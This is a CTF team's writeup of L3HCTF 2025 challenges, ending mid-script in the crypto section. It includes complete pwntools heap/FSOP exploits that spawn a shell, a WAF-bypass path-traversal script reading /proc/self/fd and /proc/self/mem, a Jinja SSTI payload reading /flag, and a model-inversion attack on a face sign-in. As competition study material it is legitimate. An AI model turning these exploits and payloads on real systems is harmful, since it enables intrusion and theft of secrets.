<!-- 来源：https://blog.xmcve.com/2025/07/15/L3HCTF2025-Writeup/ ｜ 抓取：2026-10-12 13:11 ｜ 发布：2025-07-15 -->
# L3HCTF Writeup

> 赛事：2025L3HCTF ｜ 方向：collections ｜ 原文：https://blog.xmcve.com/2025/07/15/L3HCTF2025-Writeup/
> 发布日期：2025-07-15 ｜ 抓取日期：2026-10-12
> 用途：本机离线查阅（`kb search --kind cnwp`）。**版权归原作者**，不外发、不再分发。

本次 L3HCTF2025，我们 XMCVE-Polaris 战队排名第 9 。

| 排名 |

| 队伍 |

| 总分 |

| 1 |

| SU |

| 11593.11 |

| 2 |

| Arr3stY0u |

| 10705.41 |

| 3 |

| Lilac |

| 9747.42 |

| 4 |

| N1STAR |

| 8451.15 |

| 5 |

| Spirit+ |

| 8300.47 |

| 6 |

| V&N |

| 8234.81 |

| 7 |

| AAA |

| 7822.98 |

| 8 |

| Scr1w |

| 7532.63 |

| 9 |

| XMCVE-Polaris |

| 7479.07 |

| 10 |

| UKFC |

| 7076 |

## PWN

### heack

题目分析

主要是两个功能点，fight_dragon和note_system.

fight_dragon函数存在栈溢出。

可以淹没循环索引v4实现canary保护绕过，直接修改返回地址，因为开启了pie所以只能进行短跳利用。

note_system就是典型的堆函数，有add、dele、show三种功能。

add的堆块大小在1-0x800之间，这里如果read返回值<=0会使得a1[v2]被释放却不清空指针导致UAF，但此处无法利用。

因为fight_dragon调用leave ret返回后，rbp会恢复到game函数的rbp，所以此处rbp-0x38对应s[0xf]

而note_system在调用时，会传入s作为a1即chunk_list，从而对chunk_list进行操作。

能看到这里rdi是保存在rbp-0x38处的。

综合以上几点，我们可以利用栈溢出跳到0x129A处，使得s[0xf]作为chunk_list，将chunk_list迁移到我们可控的堆上。

先进行堆风水布局，并溢出跳到0x129A后，堆布局如下。

因为chunk_list的索引最大为0x10，因此我们可以show(8)通过unsortedbin上存储的main_arena指针获取main_arena上存储的堆地址。

之后再申请一个0x20大小堆块在 free tcache bin 处布置unsortedbin的堆指针，从而再利用show(4)泄露unsortedbin上存储的libc地址。

再利用同样的方式，布置指向 tcache bin table 的指针再去dele(4)实现 tcache bin table 的劫持。

最后任意地址写打IO链即可getshell。

EXP

```python
from
 pwn 
import
 
*

def
 
add
(
idx
,
 size
,
 content
=
b'a'
)
:

 
#add chunk 0xe

 p
.
sendlineafter
(
'on: '
,
 
'1'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

 p
.
sendafter
(
'): '
,
 
str
(
size
)
)

 p
.
sendafter
(
'nt: '
,
 content
)

def
 
dele
(
idx
)
:

 p
.
sendlineafter
(
'on: '
,
 
'2'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

 

def
 
show
(
idx
)
:

 p
.
sendlineafter
(
'on: '
,
 
'3'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

while
 
1
:

 p 
=
 process
(
'./vul2'
)

 
# p = remote('1.95.8.146', 9999)

 libc 
=
 ELF
(
'./lib/libc.so.6'
)

 p
.
sendlineafter
(
'> '
,
 
'5'
)

 add
(
0xf
,
 
0x8
)

 add
(
0xe
,
 
0x8
)

 add
(
0xd
,
 
0x430
)

 add
(
0xc
,
 
0x8
)

 add
(
0xb
,
 
0x8
)

 dele
(
0xc
)

 dele
(
0xd
)

 dele
(
0xe
)

 p
.
sendlineafter
(
'on: '
,
 
'4'
)

 p
.
sendlineafter
(
'> '
,
 
'1'
)

 payload 
=
 
b'a'
*
0x103
+
p8
(
0x17
)
+
p16
(
0x529A
)

 
try
:

 p
.
sendline
(
payload
)

 show
(
0x8
)

 p
.
recvuntil
(
'---\n'
)

 heapbase 
=
 u64
(
p
.
recvline
(
)
[
:
-
1
]
.
ljust
(
8
,
 
b'\x00'
)
)
-
0x750

 heap 
=
 heapbase 
+
 
0x2e0

 
print
(
hex
(
heapbase
)
)

 add
(
1
,
 
8
,
 p64
(
heap
)
)

 show
(
4
)

 p
.
recvuntil
(
'---\n'
)

 libc
.
address 
=
 u64
(
p
.
recvline
(
)
[
:
-
1
]
.
ljust
(
8
,
 
b'\x00'
)
)
-
0x203b20

 
print
(
hex
(
libc
.
address
)
)

 stdout 
=
 libc
.
address 
+
 
0x2045c0

 wfile_jump 
=
 libc
.
address 
+
 
0x202228

 fake_io 
=
 flat
(
{

 
0x0
:
b' sh'
,

 
0xa0
:
p64
(
stdout
)
,

 
0x10
:
p64
(
libc
.
symbols
[
'system'
]
)
,

 
0x20
:
p64
(
stdout
)
,

 
0xd8
:
 p64
(
wfile_jump 
+
 
0x48
 
-
 
0x38
)
,

 
0x88
:
p64
(
stdout
-
0x30
)
,

 
0xe0
:
p64
(
stdout
-
8
)
,

 
}
,
filler
=
b'\x00'
)

 dele
(
1
)

 add
(
1
,
 
8
,
 p64
(
heapbase
+
0x10
)
)

 dele
(
4
)

 pay1 
=
 
b''

 pay1 
=
 p16
(
0
)
*
(
(
0x400
-
0x20
)
//
0x10
)
+
p16
(
1
)

 pay1 
=
 pay1
.
ljust
(
0x270
,
 
b'\x00'
)
+
p64
(
stdout
-
0x10
)

 add
(
2
,
 
0x280
,
 pay1
)

 dele
(
1
)

 add
(
1
,
 
0x3f0
,
 p64
(
0
)
*
2
+
fake_io
)

 p
.
interactive
(
)

 
break

 
except
:

 p
.
close
(
)
```

### heack_revenge

题目分析

revenge版，修复了无限栈溢出，并限制了返回地址的修改程度，只允许修改单字节，所以需要找到0x18xx的地址进行利用。

在开头发现有一个很奇怪的操作，这个令人起疑，结合先前的经验，猜测这里存在gadget。

跟踪发现果然存在，可以pop rbp将s[0]作为我们的新rbp从而劫持整个chunk_list。

之后就是和普通版差不多的利用方式，我们构造如下堆风水。

此时rbp-0x70即s[8]则是main_arena指针，通过show(8)可以泄露heap地址，然后再add(0x40)获取free的0x50大小的tcachebin并写入指向unsortedbin的指针在rbp-0x50位置，再通过show(0xc)泄露libc地址，之后和普通版一样的利用流程。

再次构造s[0xc]=heapbase+0x10，并释放二次申请劫持tcachebin table，构造任意地址写劫持stdout，打io链即可。

EXP

```python
from
 pwn 
import
 
*

def
 
add
(
idx
,
 size
,
 content
=
b'a'
)
:

 
#add chunk 0xe

 p
.
sendlineafter
(
'on: '
,
 
'1'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

 p
.
sendafter
(
'): '
,
 
str
(
size
)
)

 p
.
sendafter
(
'nt: '
,
 content
)

def
 
dele
(
idx
)
:

 p
.
sendlineafter
(
'on: '
,
 
'2'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

 

def
 
show
(
idx
)
:

 p
.
sendlineafter
(
'on: '
,
 
'3'
)

 p
.
sendlineafter
(
'): '
,
 
str
(
idx
)
)

# p = process('./vul2_revenge')

# p = gdb.debug('./vul2_revenge', 'b *$rebase(0x1828)')

p 
=
 remote
(
'1.95.8.146'
,
 
19999
)

libc 
=
 ELF
(
'./lib/libc.so.6'
)

p
.
sendlineafter
(
'> '
,
 
'5'
)

add
(
0xf
,
 
0x500
)

add
(
0xe
,
 
0x40
)

add
(
0
,
 
0x8
)

dele
(
0xf
)

add
(
0xf
,
 
0x4e0
)

dele
(
0xe
)

p
.
sendlineafter
(
'on: '
,
 
'4'
)

p
.
sendlineafter
(
'> '
,
 
'1'
)

payload 
=
 
b'a'
*
0x23
+
p8
(
0x37
)
+
p8
(
0x6a
)

p
.
sendline
(
payload
)

p
.
sendlineafter
(
'> '
,
 
'5'
)

show
(
0x8
)

p
.
recvuntil
(
'---\n'
)

heapbase 
=
 u64
(
p
.
recvline
(
)
[
:
-
1
]
.
ljust
(
8
,
 
b'\x00'
)
)
-
0x750
-
0x90
-
0x30

print
(
hex
(
heapbase
)
)

add
(
1
,
 
0x40
,
 p64
(
heapbase
+
0x790
)
)

show
(
0xc
)

p
.
recvuntil
(
'---\n'
)

libc
.
address 
=
 u64
(
p
.
recvline
(
)
[
:
-
1
]
.
ljust
(
8
,
 
b'\x00'
)
)
-
0x203b20

print
(
hex
(
libc
.
address
)
)

dele
(
1
)

add
(
1
,
 
0x40
,
 p64
(
heapbase
+
0x10
)
)

dele
(
0xc
)

stdout 
=
 libc
.
address 
+
 
0x2045c0

wfile_jump 
=
 libc
.
address 
+
 
0x202228

fake_io 
=
 flat
(
{

 
0x0
:
b' sh'
,

 
0xa0
:
p64
(
stdout
)
,

 
0x10
:
p64
(
libc
.
address
+
0x582d2
)
,

 
0x20
:
p64
(
stdout
)
,

 
0xd8
:
 p64
(
wfile_jump 
+
 
0x48
 
-
 
0x38
)
,

 
0x88
:
p64
(
stdout
-
0x30
)
,

 
0xe0
:
p64
(
stdout
-
8
)
,

}
,
filler
=
b'\x00'
)

pay1 
=
 
b''

pay1 
=
 p16
(
0
)
*
(
(
0x400
-
0x20
)
//
0x10
)
+
p16
(
1
)

pay1 
=
 pay1
.
ljust
(
0x270
,
 
b'\x00'
)
+
p64
(
stdout
-
0x10
)

add
(
2
,
 
0x280
,
 pay1
)

dele
(
1
)

add
(
1
,
 
0x3f0
,
 p64
(
0
)
*
2
+
fake_io
)

p
.
interactive
(
)
```

## WEB

### gateway_advance

```nginx
worker_processes
 
1
;

events
 
{

 
use
 epoll
;

 
worker_connections
 
10240
;

}

http
 
{

 
include
 mime.types
;

 
default_type
 text/html
;

 
access_log
 
off
;

 
error_log
 /dev/null
;

 
sendfile
 
on
;

 
init_by_lua_block
 
{

 f = io.open("/flag", "r")
 f2 = io.open("/password", "r")
 flag = f:read("*all")
 password = f2:read("*all")
 f:close()
 password = string.gsub(password, "[\n\r]", "")
 os.remove("/flag")
 os.remove("/password")
 
}

 
 
server
 
{

 
listen
 
80
 default_server
;

 
location
 /
 
{

 
content_by_lua_block
 
{

 ngx.say("hello, 
world!")

 }
 }

 location /static {
 alias /www/;
 access_by_lua_block {
 if ngx.var.remote_addr ~= 
"127.0.0.1"
 then
 ngx.exit(403)
 end
 }
 add_header Accept-Ranges bytes;
 }

 location /download {
 access_by_lua_block {
 local blacklist = {
"%."
, 
"/"
, "
;
", "flag", "proc"
}

 local args = ngx.req.get_uri_args()
 for k, v in pairs(args) do
 for _, b in ipairs(blacklist) do
 if string.find(v, b) then
 ngx.exit(403)
 end
 end
 end
 
}

 
add_header
 Content-Disposition 
"attachment; filename=download.txt"
;

 
proxy_pass
 http://127.0.0.1/static
$arg_filename
;

 
body_filter_by_lua_block
 
{

 
local
 blacklist =
 
{
"flag", "l3hsec", "l3hctf", "password", "secret", "confidential"
}

 for _, b in ipairs(blacklist) do
 if string.find(ngx.arg[1], b) then
 ngx.arg[1] = string.rep("*", string.len(ngx.arg[1]))
 end
 end
 
}

 
}

 
location
 /read_anywhere
 
{

 
access_by_lua_block
 
{

 if ngx.var.http_x_gateway_password ~= password then
 ngx.say("go find the password first!")
 ngx.exit(403)
 end
 
}

 
content_by_lua_block
 
{

 local f = io.open(ngx.var.http_x_gateway_filename, "r")
 if not f then
 ngx.exit(404)
 end
 local start = tonumber(ngx.var.http_x_gateway_start) or 0
 local length = tonumber(ngx.var.http_x_gateway_length) or 1024
 if length > 1024 * 1024 then
 length = 1024 * 1024
 end
 f:seek("set", start)
 local content = f:read(length)
 f:close()
 ngx.say(content)
 ngx.header["Content-Type"] = "application/octet-stream"
 
}

 
}

 
}

}
```

使用lua配置了nginx服务器。在定义阶段，读取了password和flag，并且flag的进程关闭了，但是password的没关，可以从fd里面读到。

download可以文件读取，但是有waf：

```lua
local
 blacklist 
=
 
{
"%."
,
 
"/"
,
 
";"
,
 
"flag"
,
 
"proc"
}

local
 args 
=
 ngx
.
req
.
get_uri_args
(
)
```

这个ngx.req.get_uri_args的参数上限默认是100 ,所以可以用这个绕过第一个waf。

然后nginx的静态目录设置有问题。 proxy_pass http://127.0.0.1/static$arg_filename; 这里的static后面没有加/所以直接filename=../etc/passwd就可以实现文件读取了

然后要读取password，直接读取的话会被waf拦掉，可以用Range: bytes=0-0来单字符读取来实现绕过

让ai写下脚本来读

```python
import
 requests

url 
=
 
"http://1.95.8.146:17794/download"

filename 
=
 
"../proc/self/fd/6"
 
# 目标文件路径

params 
=
 
{
f"a
{
i
}
"
:
 
str
(
i
)
 
for
 i 
in
 
range
(
1
,
 
101
)
}

params
[
"filename"
]
 
=
 filename

def
 
read_file_byte_by_byte
(
url
,
 params
,
 max_bytes
=
1024
*
1024
)
:

 headers 
=
 
{
}

 content 
=
 
b""

 
for
 i 
in
 
range
(
max_bytes
)
:

 headers
[
'Range'
]
 
=
 
f"bytes=
{
i
}
-
{
i
}
"

 
try
:

 r 
=
 requests
.
get
(
url
,
 params
=
params
,
 headers
=
headers
)

 
if
 r
.
status_code 
in
 
[
206
,
 
200
]
:

 chunk 
=
 r
.
content
 
if
 
not
 chunk
:

 
print
(
f"[*] 读取结束，位置
{
i
}
无数据"
)

 
break

 content 
+=
 chunk
 
print
(
f"[+] 读取字节 
{
i
}
，内容: 
{
chunk
}
"
)

 
else
:

 
print
(
f"[!] 状态码 
{
r
.
status_code
}
，停止读取"
)

 
break

 
except
 Exception 
as
 e
:

 
print
(
f"[!] 请求异常: 
{
e
}
"
)

 
break

 
return
 content

if
 __name__ 
==
 
"__main__"
:

 data 
=
 read_file_byte_by_byte
(
url
,
 params
,
 max_bytes
=
1024
)

 
print
(
"读取内容："
)

 
print
(
data
.
decode
(
errors
=
'ignore'
)
)
```

现在有password了，可以任意文件读取，但是flag被删除，并且进程也已经close了，只能从内存中找到删掉的flag。

再让ai写个脚本

```python
import
 requests

import
 re

import
 time

# === 配置项 ===

TARGET 
=
 
"http://43.138.2.216:17794/read_anywhere"

PASSWORD 
=
 
"passwordismemeispasswordsoneverwannagiveyouup"

CHUNK_SIZE 
=
 
4096
 
# 每次读取的字节数

FLAG_PREFIX 
=
 
b"L3HCTF{"

# === 读取 maps ===

def
 
get_readable_ranges
(
)
:

 headers 
=
 
{

 
"X-Gateway-Password"
:
 PASSWORD
,

 
"X-Gateway-Filename"
:
 
"/proc/self/maps"
,

 
"X-Gateway-Start"
:
 
"0"
,

 
"X-Gateway-Length"
:
 
"65536"

 
}

 
print
(
"[*] 请求 /proc/self/maps ..."
)

 r 
=
 requests
.
get
(
TARGET
,
 headers
=
headers
)

 
if
 r
.
status_code 
!=
 
200
:

 
raise
 RuntimeError
(
f"无法读取 maps: 
{
r
.
status_code
}
"
)

 ranges 
=
 
[
]

 
for
 line 
in
 r
.
text
.
splitlines
(
)
:

 m 
=
 re
.
match
(
r'^([0-9a-fA-F]+)-([0-9a-fA-F]+) ([rwxp\-]{4})'
,
 line
)

 
if
 m 
and
 
'r'
 
in
 m
.
group
(
3
)
:

 start 
=
 
int
(
m
.
group
(
1
)
,
 
16
)

 end 
=
 
int
(
m
.
group
(
2
)
,
 
16
)

 ranges
.
append
(
(
start
,
 end
)
)

 
print
(
f"[+] 找到 
{
len
(
ranges
)
}
 个可读内存段"
)

 
return
 ranges

# === 搜索内存中包含 flag 的区域 ===

def
 
search_flag_in_mem
(
ranges
)
:

 
for
 start
,
 end 
in
 ranges
:

 
print
(
f"[*] 扫描内存段: 
{
hex
(
start
)
}
 - 
{
hex
(
end
)
}
"
)

 offset 
=
 
0

 
while
 start 
+
 offset 
<
 end
:

 size 
=
 
min
(
CHUNK_SIZE
,
 end 
-
 
(
start 
+
 offset
)
)

 headers 
=
 
{

 
"X-Gateway-Password"
:
 PASSWORD
,

 
"X-Gateway-Filename"
:
 
"/proc/self/mem"
,

 
"X-Gateway-Start"
:
 
str
(
start 
+
 offset
)
,

 
"X-Gateway-Length"
:
 
str
(
size
)

 
}

 
try
:

 r 
=
 requests
.
get
(
TARGET
,
 headers
=
headers
,
 timeout
=
5
)

 
if
 r
.
status_code 
!=
 
200
:

 
print
(
f"[!] 读取失败 status=
{
r
.
status_code
}
 offset=
{
offset
}
"
)

 
break

 data 
=
 r
.
content
 
if
 FLAG_PREFIX 
in
 data
:

 index 
=
 data
.
find
(
FLAG_PREFIX
)

 
# 简单截断 flag（直到遇到右大括号或 50 字节以内）

 tail 
=
 data
[
index
:
index 
+
 
50
]

 
match
 
=
 re
.
search
(
rb'L3HCTF\{[^\}]{1,48}\}'
,
 tail
)

 
if
 
match
:

 
print
(
f"\n🎉 找到 flag: 
{
match
.
group
(
0
)
.
decode
(
)
}
"
)

 
return
 
True

 
else
:

 
print
(
f"[?] 找到前缀但无法确定完整 flag: 
{
tail
}
"
)

 
return
 
True

 offset 
+=
 size
 
except
 Exception 
as
 e
:

 
print
(
f"[!] 请求异常: 
{
e
}
"
)

 
break

 
print
(
"[-] 未找到 flag"
)

 
return
 
False

if
 __name__ 
==
 
"__main__"
:

 ranges 
=
 get_readable_ranges
(
)

 found 
=
 search_flag_in_mem
(
ranges
)

 
if
 
not
 found
:

 
print
(
"[-] flag 未找到"
)
```

### best_profile

通过代码审计可以发现

在这里对last_ip 直接干到模版上了，呢么就可以直接尝试利用这个东西进行注入，但是这个接口是依赖/get_last_ip/的

同时发现

last_ip我们是可控的，也就是我们账号最后一次登录的时候的ip

但是通过尝试后发现的是返回的是

You need to login first.呢么可想而知，我们在ip_detail的接口上是没有成功拿到last_ip的

也就是说问题出在了

```python
es 
=
 requests
.
get
(
f"http://127.0.0.1/get_last_ip/
{
username
}
"
)
```

他是通过本地拿ip的呢么，我们得想办法吧我们的参数进行缓存从而让他本地可以通过去拿ip否则是访问不到的

通过查看配置文件不难发现

这里对特殊文件作业特殊处理，有缓存，呢么我们可以伪造我们的用户名来欺骗nginx的识别

exp

```python
import
 requests

import
 random

import
 string

def
 
generate_random_png_username
(
length
=
8
)
:

 
"""生成随机用户名（格式：随机字符串 + '.png'）"""

 random_str 
=
 
''
.
join
(
random
.
choices
(
string
.
ascii_lowercase 
+
 string
.
digits
,
 k
=
length
)
)

 
return
 
f"
{
random_str
}
.png"

def
 
exploit
(
)
:

 base_url 
=
 
"your_IP"

 username 
=
 generate_random_png_username
(
)
 
# 随机生成 .png 用户名

 password 
=
 
"hacked_password"
 
# 固定密码（与原始脚本一致）

 session 
=
 requests
.
Session
(
)

 
# 更可靠的SSTI payload - 直接读取文件

 ssti_payload 
=
 
(

 
"{% set chr=lipsum.__globals__.__builtins__.chr %}"

 
"{{ lipsum.__globals__.__builtins__.open(chr(47)+chr(102)+chr(108)+chr(97)+chr(103)).read() }}"

 
)

 headers 
=
 
{
"X-Forwarded-For"
:
 ssti_payload
}

 
# 1. 注册用户

 
print
(
f"[+] 注册用户: 
{
username
}
"
)

 register_data 
=
 
{

 
"username"
:
 username
,

 
"password"
:
 password
,

 
"bio"
:
 
"SSTI Attack Demo"
,

 
"submit"
:
 
"Sign Up"

 
}

 register_response 
=
 session
.
post
(

 
f"
{
base_url
}
/register"
,

 data
=
register_data
 
)

 
print
(
register_response
.
text
)

 
# 2. 登录并注入SSTI payload

 
print
(
"\n[+] 登录并注入SSTI"
)

 login_data 
=
 
{

 
"username"
:
 username
,

 
"password"
:
 password
,

 
"submit"
:
 
"Log In"

 
}

 login_response 
=
 session
.
post
(

 
f"
{
base_url
}
/login"
,

 headers
=
headers
,

 data
=
login_data
 
)

 
print
(
login_response
.
text
)

 
# 3. 触发SSTI漏洞

 
print
(
"\n[+] 触发SSTI执行"
)

 routes 
=
 
[

 
f"/get_last_ip/
{
username
}
"
,

 
f"/ip_detail/
{
username
}
"

 
]

 
for
 route 
in
 routes
:

 
print
(
f"\nAccessing 
{
route
}
:"
)

 response 
=
 session
.
get
(
f"
{
base_url
}
{
route
}
"
)

 
print
(
response
.
text
)

if
 __name__ 
==
 
"__main__"
:

 exploit
(
)
```

由于写wp的时候环境关闭了所以我这里是本地起的服务进行复现的

### 赛博侦探

首先，我们点击“九子夺嫡”的视频链接，跳转到b站之后，发现 fromurl 是一个 http://xxx/secret/find_my_passwd 的链接，访问这个链接，就能找到这题的入口了。

第一个问题，我们去下载页面最后的 .docx 文档，查看作者即可。

第二个问题，则是根据页面中的第一张图片，根据三个不同球馆的距离，三角定位即可找到大致坐标。

第三个问题，则是去扫描识别机票的二维码，使用的是在线网站 https://online-barcode-reader.inliteresearch.com/ ，识别出相应的信息后，再询问AI得知是去福州市的机票，那么我们就可以知道这个问题的答案。

最后一个问题的答案，就是邮箱地址的前缀，提交即可跳转到一个新的页面，查看网页源代码猜测存在任意文件读取。

之后， 再通过任意文件读取，读取flag即可。

## MISC

### 量子双生影

在尝试将图片传到wsl里时就自己分成了两张图片

把多出来的那张与原图异或一下，得到另一个二维码

扫出来就是flag：L3HCTF{Quantum_ADS_XOR}

### Why not read it out

010打开附件发现是个jpg文件，改后缀可以看到如下信息

并且文件末尾有个Base64编码串，解码得到 h1nt: IGN Review

检索这个，找到一个文章： https://www.ign.com/articles/tunic-review-xbox-pc-steam，发现前两段的内容排版，和图片中的密文排版很相似（通过标点符号判断）。并且通过[TUNIC 叫你如何阅读狐狸文字]( https://www.bilibili.com/video/BV1n541117Pi/?buvid=YA487DA5FCAC6B2D4A498947588C58176705&from_spmid=search.search-result.0.0&is_story_h5=false&mid=yyvFYP8Vr7ILg1bqiwOOXw%3D%3D&p=1&plat_id=116&share_from=ugc&share_medium=iphone&share_plat=ios&share_session_id=83421EC1-F393-434A-AF99-96725C2ACC4B&share_source=QQ&share_tag=s_i&spmid=united.player-video-detail.0.0&timestamp=1752384456&unique_k=ylUpbZc&up_id=12994)，学习其发音原理，可以手搓出大部分的音标

翻译出五个句子：

The content flag is come on little brave fox

Repalce letter O with number zero letter L with one

Replace letter A with @

make free with e upcase

swap ? with ? ? ?

猜测最后一句话应该是把空格替换为 _

于是得到flag: L3HCTF{c0mE_0n_1itt1E_br@vE_f0x}

### LearnRag

在此感谢谷歌Colab和哈机密ai的大力赞助

flag有些乱 最后团队里大伙一起拼好的。

所谓拼好题就是xxxxx后面不能说了，exp和之前某次比赛差不多，图中就是所有的exp了。

L3HCTF{wowthisisembedding}

### PaperBack

直接搜 OllyDbg PaperBack 就能找到官方工具了，解出来是个 ws 文件，在线网站一把梭了

### Please Sign In

模型反演攻击

```bash
pip 
install
 torch torchvision fastapi uvicorn pillow numpy
```

```python
import
 torch

import
 torch
.
nn 
as
 nn

import
 torch
.
optim 
as
 optim

from
 torchvision
.
models 
import
 shufflenet_v2_x1_0
,
 ShuffleNet_V2_X1_0_Weights

import
 json

import
 numpy 
as
 np

from
 PIL 
import
 Image

# 加载模型

model 
=
 shufflenet_v2_x1_0
(
weights
=
ShuffleNet_V2_X1_0_Weights
.
IMAGENET1K_V1
)

model
.
fc 
=
 nn
.
Identity
(
)
 
model
.
eval
(
)

# load

with
 
open
(
'embedding.json'
,
 
'r'
)
 
as
 f
:

 user_embedding_list 
=
 json
.
load
(
f
)

user_embedding 
=
 torch
.
tensor
(
user_embedding_list
,
 dtype
=
torch
.
float32
)
.
unsqueeze
(
0
)
 
# 

# 初始化

input_image 
=
 torch
.
rand
(
(
1
,
 
3
,
 
224
,
 
224
)
,
 requires_grad
=
True
)
 
# 需要梯度

optimizer 
=
 optim
.
Adam
(
[
input_image
]
,
 lr
=
0.1
)

loss_fn 
=
 nn
.
MSELoss
(
)

# 循环

max_iters 
=
 
1000

for
 i 
in
 
range
(
max_iters
)
:

 optimizer
.
zero_grad
(
)

 gen_embedding 
=
 model
(
input_image
)

 
# 计算

 loss 
=
 loss_fn
(
gen_embedding
,
 user_embedding
)

 loss
.
backward
(
)

 optimizer
.
step
(
)

 input_image
.
data 
=
 torch
.
clamp
(
input_image
.
data
,
 
0
,
 
1
)

 
if
 i 
%
 
100
 
==
 
0
:

 
print
(
f"Iteration 
{
i
}
: Loss = 
{
loss
.
item
(
)
:
.8f
}
"
)

 
# 阈值5e-6

 
if
 loss
.
item
(
)
 
<
 
5e-6
:

 
print
(
f"Success! Loss < 5e-6 at iteration 
{
i
}
"
)

 
break

# 保存

gen_image 
=
 input_image
.
squeeze
(
0
)
.
detach
(
)

gen_image 
=
 gen_image
.
permute
(
1
,
 
2
,
 
0
)
.
numpy
(
)
 
# 转为HWC格式

gen_image 
=
 
(
gen_image 
*
 
255
)
.
astype
(
np
.
uint8
)
 
Image
.
fromarray
(
gen_image
)
.
save
(
'generated_image.png'
)

print
(
"Generated image saved as 'generated_image.png'"
)
```

```bash
curl
 
-X
 POST 
"http://1.95.8.146:50001/signin/"
 
-H
 
"Content-Type: multipart/form-data"
 
-F
 
"file=@generated_image.png"

{
"status"
:
"L3HCTF{f4c3_r3c0gn1t10n_15_n0t_s0_s3cur3_4ft3r_4ll}"
}
```

## CRYPTO

### Math_problem

记 ，把 展开有

再模掉 就有 ，乘个逆元就能得到

得到 低位后，CopperSmith恢复 即可。

```python
from
 Crypto
.
Util
.
number 
import
 
*

import
 gmpy2

n 
=
 
1031361339208727791691298627543660626410606240120564103678654539403400080866317968868129842196968695881908504164493307869679126969820723174066217814377008485456923379924853652121682069359767219423414060835725846413022799109637665041081215491777412523849107017649039242068964400703052356256244423474207673552341406331476528847104738461329766566162770505123490007005634713729116037657261941371410447717090137275138353217951485412890440960756321099770208574858093921

c 
=
 
102236458296005878146044806702966879940747405722298512433320216536239393890381990624291341014929382445849345903174490221598574856359809965659167404530660264493014761156245994411400111564065685663103513911577275735398329066710295262831185375333970116921093419001584290401132157702732101670324984662104398372071827999099732380917953008348751083912048254277463410132465011554297806390512318512896160903564287060978724650580695287391837481366347198300815022619675984

hint1 
=
 
41699797470148528118065605288197366862071963783170462567646805693192170424753713903885385414542846725515351517470807154959539734665451498128021839987009088359453952505767502787767811244460427708303466073939179073677508236152266192609771866449943129677399293427414429298810647511172104050713783858789512441818844085646242722591714271359623474775510189704720357600842458800685062043578453094042903696357669390327924676743287819794284636630926065882392099206000580093201362555407712118431477329843371699667742798025599077898845333

hint2 
=
 
10565371682545827068628214330168936678432017129758459192768614958768416450293677581352009816968059122180962364167183380897064080110800683719854438826424680653506645748730410281261164772551926020079613841220031841169753076600288062149920421974462095373140575810644453412962829711044354434460214948130078789634468559296648856777594230611436313326135647906667484971720387096683685835063221395189609633921668472719627163647225857737284122295085955645299384331967103814148801560724293703790396208078532008033853743619829338796313296528242521122038216263850878753284443416054923259279068894310509509537975210875344702115518307484576582043341455081343814378133782821979252975223992920160189207341869819491668768770230707076868854748648405256689895041414944466320313193195829115278252603228975429163616907186455903997049788262936239949070310119041141829846270634673190618136793047062531806082102640644325030011059428082270352824026797462398349982925951981419189268790800571889709446027925165953065407940787203142846496246938799390975110032101769845148364390897424165932568423505644878118670783346937251004620653142783361686327652304482423795489977844150385264586056799848907

A 
=
 
(
hint2 
-
 
1
)
 
//
 n
k 
=
 
(
A 
*
 inverse
(
3
,
n
)
)
 
%
 n
p_low 
=
 k
R
.
<
x
>
 
=
 PolynomialRing
(
Zmod
(
n
)
)

f 
=
 x
*
2
^
400
 
+
 p_low
res 
=
 f
.
monic
(
)
.
small_roots
(
X
=
2
^
112
,
beta
=
0.33
,
epsilon
=
0.02
)

p 
=
 
int
(
res
[
0
]
*
2
^
400
 
+
 p_low
)

"""
模p下就可以求解
dp = inverse(65537,p-1)
m = pow(c,dp,p)
print(long_to_bytes(m))
# L3HCTF{1s_4h1s_r3a11y_m4th?}
"""

r 
=
 gmpy2
.
gcd
(
n 
//
 p
,
hint1
)

q 
=
 n 
//
 p 
//
 r
d 
=
 inverse
(
65537
,
(
p
-
1
)
*
(
q
-
1
)
*
(
r
-
1
)
)

m 
=
 
pow
(
c
,
d
,
n
)

print
(
long_to_bytes
(
m
)
)
```

### RRRSSSAAA

由题意知

其中 是 d_small ，那么有

即

移项得到

记 ，由于 和 的数量级接近，所以 和 的数量级接近

我们再对上式模

展开

未知数为 和 ，分别记为 ，即可建立多项式

二元copper得解

```python
import
 itertools

from
 Crypto
.
Util
.
number 
import
 
*

def
 
small_roots
(
f
,
 bounds
,
 m
=
1
,
 d
=
None
)
:

 
if
 
not
 d
:

 d 
=
 f
.
degree
(
)

 
 R 
=
 f
.
base_ring
(
)

 N 
=
 R
.
cardinality
(
)

 
 f 
/=
 f
.
coefficients
(
)
.
pop
(
0
)

 f 
=
 f
.
change_ring
(
ZZ
)

 
 G 
=
 Sequence
(
[
]
,
 f
.
parent
(
)
)

 
for
 i 
in
 
range
(
m 
+
 
1
)
:

 base 
=
 N 
^
 
(
m 
-
 i
)
 
*
 f 
^
 i
 
for
 shifts 
in
 itertools
.
product
(
range
(
d
)
,
 repeat
=
f
.
nvariables
(
)
)
:

 g 
=
 base 
*
 prod
(
map
(
power
,
 f
.
variables
(
)
,
 shifts
)
)

 G
.
append
(
g
)

 
 B
,
 monomials 
=
 G
.
coefficients_monomials
(
)

 monomials 
=
 vector
(
monomials
)

 
 factors 
=
 
[
monomial
(
*
bounds
)
 
for
 monomial 
in
 monomials
]

 
for
 i
,
 factor 
in
 
enumerate
(
factors
)
:

 B
.
rescale_col
(
i
,
 factor
)

 
 B 
=
 B
.
dense_matrix
(
)
.
LLL
(
)

 
 B 
=
 B
.
change_ring
(
QQ
)

 
for
 i
,
 factor 
in
 
enumerate
(
factors
)
:

 B
.
rescale_col
(
i
,
 
1
 
/
 factor
)

 
 H 
=
 Sequence
(
[
]
,
 f
.
parent
(
)
.
change_ring
(
QQ
)
)

 
for
 h 
in
 
filter
(
None
,
 B 
*
 monomials
)
:

 H
.
append
(
h
)

 I 
=
 H
.
ideal
(
)

 
if
 I
.
dimension
(
)
 
==
 
-
1
:

 H
.
pop
(
)

 
elif
 I
.
dimension
(
)
 
==
 
0
:

 roots 
=
 
[
]

 
for
 root 
in
 I
.
variety
(
ring
=
ZZ
)
:

 root 
=
 
tuple
(
R
(
root
[
var
]
)
 
for
 var 
in
 f
.
variables
(
)
)

 roots
.
append
(
root
)

 
return
 roots
 
return
 
[
]

N 
=
 
